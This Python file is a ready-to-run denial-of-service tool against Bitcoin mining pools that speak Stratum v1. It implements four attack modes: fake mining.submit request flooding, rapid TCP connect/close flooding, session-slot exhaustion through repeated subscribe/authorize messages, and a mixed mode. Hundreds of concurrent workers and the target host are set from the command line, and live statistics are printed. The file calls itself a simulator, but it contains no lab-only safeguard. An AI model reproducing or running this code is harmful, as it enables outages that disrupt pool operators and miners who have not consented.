#!/usr/bin/env python3
"""
Bitcoin Mining Pool Attack Simulator
Supports: Request Flooding, TCP DDoS, Session Exhaustion, Mixed Attack
Protocol: Stratum v1 (TCP/JSON-RPC)
Usage: python pool_attack.py --host stratum.example.com --port 3333 --method request_flood --workers 500 --duration 30
"""

import asyncio
import json
import logging
import time
import random
import string
import argparse
import signal
from dataclasses import dataclass
from typing import List, Dict, Optional, Tuple
from collections import defaultdict

# ------------------------------------------------------------------
# Configuration
# ------------------------------------------------------------------
@dataclass
class AttackConfig:
    host: str = "stratum.example.com"
    port: int = 3333
    duration: int = 60
    workers: int = 300
    method: str = "request_flood"  # request_flood | tcp_ddos | session_exhaust | mixed
    delay_range: Tuple[float, float] = (0.0, 0.02)  # per-request jitter in seconds
    custom_payload: Optional[str] = None

# ------------------------------------------------------------------
# Metrics Tracker
# ------------------------------------------------------------------
class Metrics:
    def __init__(self):
        self.sent: int = 0
        self.failed: int = 0
        self.connections_opened: int = 0
        self.connections_closed: int = 0
        self.latency_sum: float = 0.0
        self.latency_count: int = 0
        self.start_time: float = time.time()
        self._lock = asyncio.Lock()

    async def record(self, success: bool, latency: float = 0.0):
        async with self._lock:
            if success:
                self.sent += 1
                if latency > 0:
                    self.latency_sum += latency
                    self.latency_count += 1
            else:
                self.failed += 1

    def log_stats(self):
        elapsed = time.time() - self.start_time
        avg_lat = (self.latency_sum / self.latency_count) * 1000 if self.latency_count else 0
        active = self.connections_opened - self.connections_closed
        print(f"[📊 Stats] Uptime: {elapsed:.1f}s | Sent: {self.sent:,} | Failed: {self.failed:,} | "
              f"Avg Latency: {avg_lat:.1f}ms | Active Conn: {active}")

# ------------------------------------------------------------------
# Stratum Message Helpers
# ------------------------------------------------------------------
def _rand_hex(n: int = 8) -> str:
    return "".join(random.choices("0123456789abcdef", k=n))

def _rand_worker() -> str:
    return f"worker_{random.randint(1000,9999)}:{random.randint(100,999)}"

def craft_submit_payload(job_id: str = None) -> bytes:
    """Create a fake mining.submit JSON-RPC message"""
    msg = {
        "id": random.randint(1, 9999),
        "method": "mining.submit",
        "params": [
            _rand_worker(),
            job_id or _rand_hex(16),
            _rand_hex(8),          # timestamp
            _rand_hex(8),          # nonce
            _rand_hex(16)         # extranonce2
        ]
    }
    return (json.dumps(msg) + "\n").encode("utf-8")

def craft_subscribe_payload() -> bytes:
    msg = {"id": random.randint(1,9999), "method": "mining.subscribe", "params": ["PythonAttacker/1.0"]}
    return (json.dumps(msg) + "\n").encode("utf-8")

def craft_authorize_payload(worker: str = None) -> bytes:
    msg = {
        "id": random.randint(1,9999),
        "method": "mining.authorize",
        "params": [worker or _rand_worker(), "x"]
    }
    return (json.dumps(msg) + "\n").encode("utf-8")

# ------------------------------------------------------------------
# Attack Executor
# ------------------------------------------------------------------
class StratumAttacker:
    def __init__(self, cfg: AttackConfig):
        self.cfg = cfg
        self.metrics = Metrics()
        self.stop = asyncio.Event()
        self.tasks: List[asyncio.Task] = []
        self._setup_logging()

    def _setup_logging(self):
        logging.basicConfig(
            level=logging.INFO,
            format="%(asctime)s [%(levelname)s] %(message)s",
            datefmt="%H:%M:%S"
        )
        self.logger = logging.getLogger("PoolAttacker")

    async def _connect(self) -> Tuple[asyncio.StreamReader, asyncio.StreamWriter]:
        reader, writer = await asyncio.open_connection(self.cfg.host, self.cfg.port)
        self.metrics.connections_opened += 1
        return reader, writer

    def _close(self, writer: asyncio.StreamWriter):
        if not writer.at_eof():
            writer.close()
            try: writer.wait_closed()
            except Exception: pass
        self.metrics.connections_closed += 1

    # --------------------------------------------------------------
    # Attack Strategies
    # --------------------------------------------------------------
    async def request_flood_worker(self, worker_id: int):
        """Send fake mining.submit at high volume"""
        reader, writer = await self._connect()
        try:
            while not self.stop.is_set():
                start = time.perf_counter()
                payload = craft_submit_payload()
                writer.write(payload)
                await writer.drain()
                latency = time.perf_counter() - start
                await self.metrics.record(True, latency)
                await asyncio.sleep(random.uniform(*self.cfg.delay_range))
        except Exception as e:
            await self.metrics.record(False)
        finally:
            self._close(writer)

    async def tcp_ddos_worker(self, worker_id: int):
        """Rapidly open/close TCP connections + send minimal payload"""
        while not self.stop.is_set():
            try:
                start = time.perf_counter()
                reader, writer = await self._connect()
                writer.write(b"{}\n")
                await writer.drain()
                latency = time.perf_counter() - start
                await self.metrics.record(True, latency)
                self._close(writer)
                await asyncio.sleep(random.uniform(*self.cfg.delay_range))
            except Exception:
                await self.metrics.record(False)

    async def session_exhaust_worker(self, worker_id: int):
        """Cycle subscribe -> authorize to exhaust pool worker slots"""
        reader, writer = await self._connect()
        try:
            while not self.stop.is_set():
                start = time.perf_counter()
                writer.write(craft_subscribe_payload())
                writer.write(craft_authorize_payload())
                await writer.drain()
                # Drain a chunk to keep connection alive but not fully reading
                try:
                    await asyncio.wait_for(reader.read(64), timeout=0.1)
                except asyncio.TimeoutError:
                    pass
                latency = time.perf_counter() - start
                await self.metrics.record(True, latency)
                await asyncio.sleep(random.uniform(*self.cfg.delay_range))
        except Exception:
            await self.metrics.record(False)
        finally:
            self._close(writer)

    async def mixed_worker(self, worker_id: int):
        """Randomly pick an attack vector per iteration"""
        reader, writer = await self._connect()
        strategies = [self.request_flood_worker, self.tcp_ddos_worker, self.session_exhaust_worker]
        try:
            while not self.stop.is_set():
                start = time.perf_counter()
                writer.write(random.choice([
                    craft_submit_payload(),
                    craft_subscribe_payload(),
                    craft_authorize_payload()
                ]))
                await writer.drain()
                latency = time.perf_counter() - start
                await self.metrics.record(True, latency)
                await asyncio.sleep(random.uniform(*self.cfg.delay_range))
        except Exception:
            await self.metrics.record(False)
        finally:
            self._close(writer)

    # --------------------------------------------------------------
    # Orchestrator
    # --------------------------------------------------------------
    async def run(self):
        self.logger.info(f"🚀 Starting attack | Target: {self.cfg.host}:{self.cfg.port} | "
                         f"Method: {self.cfg.method} | Workers: {self.cfg.workers} | Duration: {self.cfg.duration}s")

        # Map method to worker coroutine
        worker_map = {
            "request_flood": self.request_flood_worker,
            "tcp_ddos": self.tcp_ddos_worker,
            "session_exhaust": self.session_exhaust_worker,
            "mixed": self.mixed_worker
        }
        worker_fn = worker_map.get(self.cfg.method)
        if not worker_fn:
            raise ValueError(f"Unknown method: {self.cfg.method}")

        # Launch workers
        self.tasks = [asyncio.create_task(worker_fn(i)) for i in range(self.cfg.workers)]

        # Periodic stats
        stat_task = asyncio.create_task(self._stats_loop())

        # Wait for duration or stop signal
        await asyncio.wait_for(self.stop.wait(), timeout=self.cfg.duration)
        self.logger.info("⏱️ Attack duration reached. Stopping workers...")
        self.stop.set()

        await asyncio.gather(*self.tasks, return_exceptions=True)
        await stat_task
        self.metrics.log_stats()
        self.logger.info("✅ Attack completed.")

    async def _stats_loop(self):
        while not self.stop.is_set():
            self.metrics.log_stats()
            await asyncio.sleep(5)

# ------------------------------------------------------------------
# CLI & Entry Point
# ------------------------------------------------------------------
def parse_args() -> AttackConfig:
    p = argparse.ArgumentParser(description="Bitcoin Mining Pool Attack Simulator")
    p.add_argument("--host", default="stratum.example.com", help="Pool Stratum host")
    p.add_argument("--port", type=int, default=3333, help="Pool Stratum port")
    p.add_argument("--method", default="request_flood",
                   choices=["request_flood", "tcp_ddos", "session_exhaust", "mixed"])
    p.add_argument("--workers", type=int, default=300, help="Concurrent attack workers")
    p.add_argument("--duration", type=int, default=60, help="Attack duration in seconds")
    p.add_argument("--min_delay", type=float, default=0.0, help="Min delay between requests (s)")
    p.add_argument("--max_delay", type=float, default=0.02, help="Max delay between requests (s)")
    args = p.parse_args()
    return AttackConfig(
        host=args.host,
        port=args.port,
        duration=args.duration,
        workers=args.workers,
        method=args.method,
        delay_range=(args.min_delay, args.max_delay)
    )

async def main():
    cfg = parse_args()
    attacker = StratumAttacker(cfg)

    # Graceful shutdown on Ctrl+C
    loop = asyncio.get_running_loop()
    for sig in (signal.SIGINT, signal.SIGTERM):
        loop.add_signal_handler(sig, lambda: attacker.stop.set())

    await attacker.run()

if __name__ == "__main__":
    asyncio.run(main())
